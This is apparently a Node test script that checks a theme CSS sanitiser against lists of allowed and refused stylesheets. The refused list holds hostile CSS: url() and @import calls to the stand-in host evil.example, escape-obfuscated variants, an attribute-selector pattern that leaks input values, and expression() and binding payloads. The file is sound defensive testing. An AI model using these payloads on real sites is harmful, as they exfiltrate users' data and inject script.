#!/usr/bin/env node
/**
 * Checks the theme CSS rule (src/theme/cssSafety.ts) against the same vectors as the
 * server's (equinox internal/themecss/themecss_test.go). Keep the two lists in step: a theme
 * the server accepts must apply here, and one it refuses must not.
 * Run: npm run check:theme-css
 *
 * No dependencies: Node (>= 23.6) strips the types from the .ts module itself.
 */
import { checkThemeCss, THEME_CSS_MAX } from '../src/theme/cssSafety.ts';

const allowed = [
  '',
  ':root { --color-primary: #ff0000; }',
  '.message { border-radius: 4px; background: linear-gradient(#000, #111); }',
  'body { background-image: url(data:image/png;base64,iVBORw0KGgo=); }',
  'body { background-image: url("data:image/webp;base64,AAAA"); }',
  "body { background: URL( 'data:image/jpeg;base64,AAAA' ); }",
  '.x { filter: url(#glow); }',
  '.x::before { content: "\\f007"; }',
  '@media (max-width: 600px) { .x { display: none; } }',
  '@keyframes spin { to { transform: rotate(1turn); } }',
  '.sources { color: red; } /* src is a word, src( is a function */',
  '@im/**/port "x.css";',
];

const refused = [
  '@import "https://evil.example/x.css";',
  '@IMPORT url(x.css);',
  '@\\69mport "x.css";',
  '@font-face { font-family: x; src: url(https://evil.example/f.woff2); }',
  'input[value^="a"] { background: url(https://evil.example/?a); }',
  '.x { background: url( https://evil.example ); }',
  '.x { background: u\\72l(https://evil.example); }',
  '.x { background: \\75 rl(https://evil.example); }',
  '.x { background: url("//evil.example/x.png"); }',
  '.x { background: url(data:image/svg+xml;utf8,<svg/>); }',
  '.x { background: url(data:text/html,hi); }',
  '.x { background: image-set("https://evil.example/x.png" 1x); }',
  '.x { background: -webkit-image-set("https://evil.example/x.png" 1x); }',
  '.x { background-image: src("https://evil.example/x.png"); }',
  '.x { width: expression(alert(1)); }',
  '.x { -moz-binding: url(x.xml#y); }',
  '.x { behavior: url(x.htc); }',
  '.x { cursor: url(https://evil.example/c.cur), auto; }',
  '.x { background: url (https://evil.example); }',
];

let failed = 0;
const fail = (msg) => {
  console.error(`FAIL ${msg}`);
  failed++;
};
for (const css of allowed) {
  const p = checkThemeCss(css);
  if (p) fail(`refused ${JSON.stringify(css)}: ${p}`);
}
for (const css of refused) {
  const p = checkThemeCss(css);
  if (p !== 'forbidden') fail(`allowed ${JSON.stringify(css)} (${p})`);
}
if (checkThemeCss('a'.repeat(THEME_CSS_MAX + 1)) !== 'too_long') fail('too long');
if (checkThemeCss('a\0b') !== 'invalid') fail('NUL');

if (failed) process.exitCode = 1;
else console.log(`theme CSS: ${allowed.length + refused.length + 2} checks passed`);
